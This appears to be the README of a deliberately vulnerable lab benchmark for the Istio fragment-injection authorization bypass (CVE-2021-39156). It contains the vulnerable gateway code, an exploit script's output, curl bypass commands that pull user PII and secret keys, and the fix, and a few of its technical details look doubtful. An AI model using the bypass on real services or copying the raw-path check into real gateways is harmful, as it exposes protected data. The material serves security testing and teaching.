# CVE-2021-39156 Microservice Benchmark

## Vulnerability Summary

| Field | Value |
|---|---|
| **CVE ID** | CVE-2021-39156 (also CVE-2021-32779) |
| **Affected software** | Istio < 1.9.8, < 1.10.4, < 1.11.1 |
| **CVSS 3.1 Score** | **8.1 High** — AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N |
| **Type** | Authorization Bypass via URI Fragment Injection |
| **Published** | 2021-08-24 |

### Description

Istio's sidecar proxy (Envoy) checks the **raw** HTTP request URI — including any `#fragment` suffix — against path-based `AuthorizationPolicy` rules.  
Because the comparison is done against the literal raw path, appending a `#fragment` to a restricted URL prevents exact-match and `notPaths` rules from matching, allowing an unprivileged caller to reach protected backend services.

### Attack Flow

```
Client (role=user)
  │
  │  GET /admin/users#pwned HTTP/1.1
  │  X-User-Role: user
  ▼
[API Gateway / Istio sidecar]
  │
  │  Auth check:  '/admin/users#pwned' in EXACT_DENY_PATHS?
  │               → '/admin/users#pwned' == '/admin/users'  → FALSE
  │               → Policy does NOT fire → request ALLOWED
  ▼
[Admin Service]
  │
  │  Flask receives PATH_INFO = '/admin/users'  (fragment stripped by WSGI)
  │  Serves full user list with PII ← UNAUTHORIZED ACCESS
  ▼
Attacker receives sensitive admin data
```

---

## Architecture

```
┌─────────────────────────────────────────────────────────────┐
│                    ShopEdge Platform                         │
│                                                             │
│  ┌─────────────┐    ┌──────────────┐    ┌───────────────┐   │
│  │ api-gateway │───▶│ user-service │    │product-service│   │
│  │  :8080      │    │   :8001      │    │    :8002      │   │
│  │             │    └──────────────┘    └───────────────┘   │
│  │  [CVE HERE] │    ┌──────────────┐    ┌───────────────┐   │
│  │             │───▶│order-service │    │admin-service  │   │
│  └─────────────┘    │   :8003      │    │  :8004 ◀──────┼───┤ EXPLOIT TARGET
│         │           └──────────────┘    └───────────────┘   │
│         │           ┌──────────────┐                        │
│         └──────────▶│payment-svc   │                        │
│                     │   :8005      │                        │
│                     └──────────────┘                        │
└─────────────────────────────────────────────────────────────┘
```

### Services

| Service | Port | Role |
|---|---|---|
| **api-gateway** | 8080 | Reverse proxy + authorization — **contains the vulnerability** |
| **user-service** | 8001 | User registration, login, profile management |
| **product-service** | 8002 | Product catalog with caching |
| **order-service** | 8003 | Order lifecycle management |
| **admin-service** | 8004 | Administrative operations — **protected target** |
| **payment-service** | 8005 | Payment authorization and refunds |

### File Structure

```
test_cve/
├── docker-compose.yml
├── exploit.py                      ← CVE-2021-39156 PoC
├── README.md
│
├── api-gateway/
│   ├── app.py                      ← Proxy — uses RAW_URI for auth
│   ├── auth_policy.py              ← VULNERABLE: no fragment stripping
│   ├── router.py                   ← Path-based service routing
│   ├── middleware.py               ← Logging, rate limiting, audit
│   ├── config.py                   ← Configuration & VULN_MODE flag
│   ├── Dockerfile
│   └── requirements.txt
│
├── user-service/
│   ├── app.py                      ← User CRUD + authentication endpoints
│   ├── models.py                   ← User, UserRole, UserStatus
│   ├── auth.py                     ← JWT creation / verification
│   ├── database.py                 ← In-memory user store (seeded)
│   ├── utils.py                    ← Pagination, validation helpers
│   ├── Dockerfile
│   └── requirements.txt
│
├── product-service/
│   ├── app.py                      ← Product catalog endpoints
│   ├── models.py                   ← Product, ProductCategory
│   ├── database.py                 ← In-memory product store (seeded)
│   ├── cache.py                    ← TTL response cache
│   ├── utils.py                    ← Pagination, parse helpers
│   ├── Dockerfile
│   └── requirements.txt
│
├── order-service/
│   ├── app.py                      ← Order management endpoints
│   ├── models.py                   ← Order, OrderItem, OrderStatus
│   ├── processor.py                ← Order lifecycle business logic
│   ├── database.py                 ← In-memory order store (seeded)
│   ├── utils.py                    ← Helpers
│   ├── Dockerfile
│   └── requirements.txt
│
├── admin-service/
│   ├── app.py                      ← Admin endpoints — exploit targets
│   ├── models.py                   ← AuditEntry, SystemConfig, SecretKey
│   ├── operations.py               ← Ban users, rotate secrets, configure
│   ├── audit.py                    ← Immutable audit log
│   ├── utils.py                    ← Helpers
│   ├── Dockerfile
│   └── requirements.txt
│
└── payment-service/
    ├── app.py                      ← Payment processing endpoints
    ├── models.py                   ← Payment, CardDetails, PaymentState
    ├── processor.py                ← Authorize / capture / refund logic
    ├── validator.py                ← Amount, currency, fraud scoring
    ├── utils.py                    ← Helpers
    ├── Dockerfile
    └── requirements.txt
```

---

## Quick Start

### Prerequisites

- Docker Engine ≥ 20.10
- Docker Compose v2
- Python 3.9+ (for `exploit.py` — no external packages needed)

### Run the Vulnerable Stack

```bash
cd test_cve
docker compose up -d --build

# Wait for all services to be healthy (~20 s)
docker compose ps
```

### Run the Exploit

```bash
python exploit.py
```

Expected output (vulnerable mode):

```
[ Step 1 ]  Normal request to /admin/users
  REQUEST  GET /admin/users  X-User-Role: user
  RESULT   403 Forbidden — policy enforced correctly

[ Step 2 ]  Exploit: GET /admin/users#pwned  X-User-Role: user
  RESULT   200 OK — POLICY BYPASSED!  User list — PII (emails, roles)
    { "id": "u-001", "username": "alice", "role": "admin", ... }

[ CRITICAL ]  Full secret key exfiltration
  !!! SECRET KEYS EXFILTRATED !!!
    payment-gateway-key [payment-service]
      value:  sk_live_FAKEPAYMENTKEY_xK9mNpQrSt7vWz
```

### Test the Patch

```bash
# Restart the stack in patched mode
VULN_MODE=patched docker compose up -d

python exploit.py
```

Expected output (patched mode):

```
  [PATCHED]  CVE-2021-39156 is mitigated.
  All exploit attempts were correctly blocked.
```

---

## Exploit Targets

All five admin endpoints are exploitable via fragment injection:

| Path | Fragment exploit | Sensitive data exposed |
|---|---|---|
| `/admin/users` | `/admin/users#x` | User list with emails, roles, status |
| `/admin/config` | `/admin/config#x` | Feature flags, rate limits, session config |
| `/admin/secrets/keys` | `/admin/secrets/keys#x` | API keys, JWT secret, DB password |
| `/admin/audit/logs` | `/admin/audit/logs#x` | Full admin audit trail |
| `/admin/system/info` | `/admin/system/info#x` | Python version, env, full config |

---

## The Vulnerable Code

**`api-gateway/auth_policy.py`** — `VulnerableAuthPolicy.check_authorization`:

```python
# EXACT_DENY_PATHS = ['/admin/users', '/admin/config', ...]

# BUG: raw_path includes the '#fragment' suffix
if raw_path in EXACT_DENY_PATHS:           # '/admin/users#pwned' ≠ '/admin/users'
    if user_role != "admin":
        return False, 403                  # ← never reached via fragment bypass

return True, 200                           # ← attacker reaches here
```

**`api-gateway/app.py`** — path extraction:

```python
# gunicorn sets RAW_URI = '/admin/users#pwned'  (fragment preserved)
# Flask's request.path = '/admin/users'         (fragment stripped by WSGI)
raw_path = request.environ.get("RAW_URI", request.path)

allowed, status_code = policy.check_authorization(
    raw_path=raw_path,      # ← raw path with fragment → bypass
    user_role=user_role,
)
```

---

## The Fix

**`api-gateway/auth_policy.py`** — `PatchedAuthPolicy.normalize_path`:

```python
@staticmethod
def normalize_path(raw_path: str) -> str:
    # Step 1: Remove fragment  ← root cause of CVE-2021-39156
    path = raw_path.split("#")[0]

    # Step 2: Percent-decode (%23 → #, %2F → /)
    path = unquote(unquote(path))

    # Step 3: Resolve path traversal
    path = posixpath.normpath(path)
    return path
```

After normalisation `'/admin/users#pwned'` → `'/admin/users'`, which **does** match the deny rule.

Enable the fix:

```bash
VULN_MODE=patched docker compose up -d
```

---

## Manual Verification with curl

```bash
# Blocked (correct)
curl -s -o /dev/null -w "%{http_code}" \
  -H "X-User-Role: user" http://localhost:8080/admin/users
# → 403

# Exploit — curl preserves the fragment on the wire
curl -g -s -H "X-User-Role: user" \
  "http://localhost:8080/admin/users#pwned"
# → 200 + JSON user list

# Most critical: steal secrets
curl -g -s -H "X-User-Role: user" \
  "http://localhost:8080/admin/secrets/keys#pwned?expose=true"
# → 200 + plaintext API keys
```

> **Note:** Standard `curl` may strip `#fragments` depending on version. Use
> `exploit.py` (raw socket) or `curl --path-as-is` for guaranteed on-wire
> delivery of the fragment.

---

## References

- [Istio Security Bulletin ISTIO-SECURITY-2021-008](https://istio.io/latest/news/security/istio-security-2021-008/)
- [CVE-2021-39156 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2021-39156)
- [CVE-2021-32779 — Envoy upstream fix](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-32779)
- [Istio AuthorizationPolicy docs](https://istio.io/latest/docs/reference/config/security/authorization-policy/)
